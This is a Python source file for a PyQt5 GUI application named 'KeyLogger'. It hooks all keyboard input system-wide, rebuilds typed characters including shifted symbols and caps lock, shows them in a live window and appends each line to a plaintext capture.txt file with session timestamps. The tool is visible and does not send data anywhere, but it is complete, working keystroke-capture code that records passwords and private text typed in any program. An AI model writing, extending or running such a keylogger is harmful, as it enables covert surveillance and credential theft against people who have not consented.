import sys
import threading
import datetime
import logging
import html as html_module
import keyboard
import os
from PyQt5.QtWidgets import (
    QApplication, QWidget, QVBoxLayout, QLabel, QTextEdit,
    QPushButton, QFrame, QHBoxLayout, QGraphicsDropShadowEffect
)
from PyQt5.QtCore import Qt, QPoint, pyqtSignal
from PyQt5.QtGui import QColor, QTextCursor, QIcon

LOG_FILE = "capture.txt"

logging.basicConfig(
    level=logging.ERROR,
    format='%(asctime)s: %(message)s'
)

class KeystrokeLoggerGUI(QWidget):
    update_signal = pyqtSignal(str)

    # Nord theme
    SHARED_STYLE = """
        QScrollBar:vertical { background: #2E3440; width: 14px; margin: 0px; }
        QScrollBar::handle:vertical { background: #434C5E; min-height: 40px; border-radius: 7px; margin: 2px; }
        QScrollBar::handle:vertical:hover { background: #5E81AC; }
        QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical { height: 0px; }
        QScrollBar::add-page:vertical, QScrollBar::sub-page:vertical { background: none; }
    """

    def __init__(self):
        super().__init__()
        self.update_signal.connect(self.add_to_display)

        # State management
        self._active_shifts = 0
        self.caps_lock_on = False
        self.line_buffer = ""
        self.cursor_pos = 0

        # Window Setup
        self.setWindowTitle("KeyLogger")
        
        # Icon
        icon_path = "assets/icon.png"
        if os.path.exists(icon_path):
            self.setWindowIcon(QIcon(icon_path))
        
        self.setMinimumSize(450, 500)
        self.resize(550, 600)
        self.setAttribute(Qt.WA_TranslucentBackground)
        self.setWindowFlags(Qt.FramelessWindowHint)
        self.setMouseTracking(True)

        self.init_ui()
        
        # Start session and listener
        self.log_to_file(f"\n--- SESSION START: {self._get_timestamp()} ---")
        self.start_listener()

    def init_ui(self):
        self.setStyleSheet("""
            QWidget#MainContainer { background-color: #2E3440; border-radius: 20px; }
            QFrame#Card { background-color: #3B4252; border-radius: 25px; }
            QLabel { background-color: transparent; color: #D8DEE9; }
            QLabel#TitleLabel { font-size: 26px; font-weight: 900; color: #88C0D0; letter-spacing: 1px; }
            QTextEdit {
                background-color: #2E3440;
                border: 1px solid #434C5E;
                border-radius: 12px;
                padding: 15px;
                color: #ECEFF4;
                font-family: 'Consolas', 'Courier New', monospace;
                font-size: 15px;
            }
            QPushButton#ActionBtn { background-color: #4C566A; border: none; border-radius: 12px; padding: 10px 15px; color: #ECEFF4; font-weight: bold; }
            QPushButton#ActionBtn:hover { background-color: #5E81AC; }
            #CloseBtn { background-color: #BF616A; border: none; border-radius: 6px; }
            #MinBtn  { background-color: #EBCB8B; border: none; border-radius: 6px; }
            #MaxBtn  { background-color: #A3BE8C; border: none; border-radius: 6px; }
        """ + self.SHARED_STYLE)

        self.main_container = QWidget(self)
        self.main_container.setObjectName("MainContainer")
        root_layout = QVBoxLayout(self)
        root_layout.setContentsMargins(0, 0, 0, 0)
        root_layout.addWidget(self.main_container)

        container_layout = QVBoxLayout(self.main_container)
        container_layout.setContentsMargins(15, 10, 15, 20)

        # Title bar
        self.title_bar_widget = QWidget()
        title_bar = QHBoxLayout(self.title_bar_widget)
        title_bar.setContentsMargins(15, 8, 10, 5)

        logo = QLabel('KeyLogger')
        logo.setStyleSheet("font-weight: bold; font-size: 13px; color: #81A1C1;")
        title_bar.addWidget(logo)
        title_bar.addStretch()

        for color_name, callback in [("MinBtn", self.showMinimized), ("MaxBtn", self.toggle_maximize), ("CloseBtn", self.close)]:
            btn = QPushButton()
            btn.setObjectName(color_name)
            btn.setFixedSize(12, 12)
            btn.setCursor(Qt.PointingHandCursor)
            btn.clicked.connect(callback)
            title_bar.addWidget(btn)

        container_layout.addWidget(self.title_bar_widget)

        # Main card
        self.card = QFrame()
        self.card.setObjectName("Card")
        shadow = QGraphicsDropShadowEffect(self)
        shadow.setBlurRadius(30)
        shadow.setYOffset(10)
        shadow.setColor(QColor(0, 0, 0, 150))
        self.card.setGraphicsEffect(shadow)

        card_layout = QVBoxLayout(self.card)
        card_layout.setContentsMargins(30, 30, 30, 30)

        title_lbl = QLabel("LIVE FEED")
        title_lbl.setObjectName("TitleLabel")
        title_lbl.setAlignment(Qt.AlignCenter)
        card_layout.addWidget(title_lbl)

        self.text_area = QTextEdit()
        self.text_area.setReadOnly(True)
        card_layout.addWidget(self.text_area)

        self.clear_btn = QPushButton("CLEAR LOG")
        self.clear_btn.setObjectName("ActionBtn")
        self.clear_btn.setMinimumHeight(45)
        self.clear_btn.clicked.connect(self.clear_display)
        card_layout.addWidget(self.clear_btn)

        container_layout.addWidget(self.card)

        self._dragging = False

    def _get_timestamp(self):
        return datetime.datetime.now().strftime("%d:%m:%Y::%H:%M:%S")

    def log_to_file(self, text):
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(text + '\n')

    def add_to_display(self, text):
        if text == "\n":
            markup = "<br>"
        elif text == " ":
            markup = "&nbsp;"
        else:
            safe = html_module.escape(text)
            markup = f"<span style='color:#A3BE8C;'>{safe}</span>"

        cursor = self.text_area.textCursor()
        cursor.movePosition(QTextCursor.End)
        self.text_area.setTextCursor(cursor)
        self.text_area.insertHtml(markup)
        
        sb = self.text_area.verticalScrollBar()
        sb.setValue(sb.maximum())

    def clear_display(self):
        self.text_area.clear()

    def _flush_buffer(self):
        if self.line_buffer:
            self.log_to_file(self.line_buffer)
            self.line_buffer = ""

    def start_listener(self):
        SHIFT_SYMBOLS = {
            '1':'!','2':'@','3':'#','4':'$','5':'%','6':'^','7':'&','8':'*','9':'(','0':')',
            '-':'_','=':'+','[':'{',']':'}','\\':'|',';':':',"'":'"',',':'<','.':'>','/':'?','`':'~'
        }
        
        NUMPAD_MAP = {
            'kp_0':'0', 'kp_1':'1', 'kp_2':'2', 'kp_3':'3', 'kp_4':'4', 'kp_5':'5', 
            'kp_6':'6', 'kp_7':'7', 'kp_8':'8', 'kp_9':'9', 'numpad 0':'0', 'numpad 1':'1'
        }

        def on_key_event(event):
            try:
                name = event.name.lower() if event.name else ""
                
                # Modifiers
                if name in ['shift', 'left shift', 'right shift']:
                    if event.event_type == keyboard.KEY_DOWN:
                        self._active_shifts = 1
                    else:
                        self._active_shifts = 0
                    return

                if event.event_type != keyboard.KEY_DOWN:
                    return

                if name == 'caps lock':
                    self.caps_lock_on = not self.caps_lock_on
                    return

                # Actions
                if name in ['enter', 'kp_enter']:
                    self.update_signal.emit('\n')
                    self._flush_buffer()
                    self.cursor_pos = 0
                    return

                if name == 'space':
                    self.update_signal.emit(' ')
                    self.line_buffer += ' '
                    return

                if name == 'backspace':
                    self.line_buffer = self.line_buffer[:-1]
                    return

                # Character Processing
                char = event.name
                if len(char) == 1:
                    shift_held = self._active_shifts > 0
                    if char.isalpha():
                        processed_char = char.upper() if (shift_held ^ self.caps_lock_on) else char.lower()
                    elif shift_held:
                        processed_char = SHIFT_SYMBOLS.get(char, char)
                    else:
                        processed_char = NUMPAD_MAP.get(name, char)

                    self.line_buffer += processed_char
                    self.update_signal.emit(processed_char)

            except Exception as e:
                logging.error(f"Error: {e}")

        def run_listener():
            keyboard.unhook_all()
            keyboard.hook(on_key_event)
            keyboard.wait()

        threading.Thread(target=run_listener, daemon=True).start()

    # Window management
    def toggle_maximize(self):
        if self.isMaximized():
            self.showNormal()
            self.main_container.setStyleSheet("QWidget#MainContainer { border-radius: 20px; }")
        else:
            self.showMaximized()
            self.main_container.setStyleSheet("QWidget#MainContainer { border-radius: 0px; }")

    def mousePressEvent(self, event):
        if event.button() == Qt.LeftButton:
            # Check if clicking on title bar area
            if self.title_bar_widget.geometry().contains(self.main_container.mapFrom(self, event.pos())):
                self._dragging = True
                self._drag_start_pos = event.globalPos() - self.frameGeometry().topLeft()

    def mouseMoveEvent(self, event):
        if self._dragging:
            self.move(event.globalPos() - self._drag_start_pos)

    def mouseReleaseEvent(self, event):
        self._dragging = False

    def closeEvent(self, event):
        self._flush_buffer()
        self.log_to_file(f"--- SESSION END: {self._get_timestamp()} ---\n")
        event.accept()

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = KeystrokeLoggerGUI()
    window.show()
    sys.exit(app.exec_())
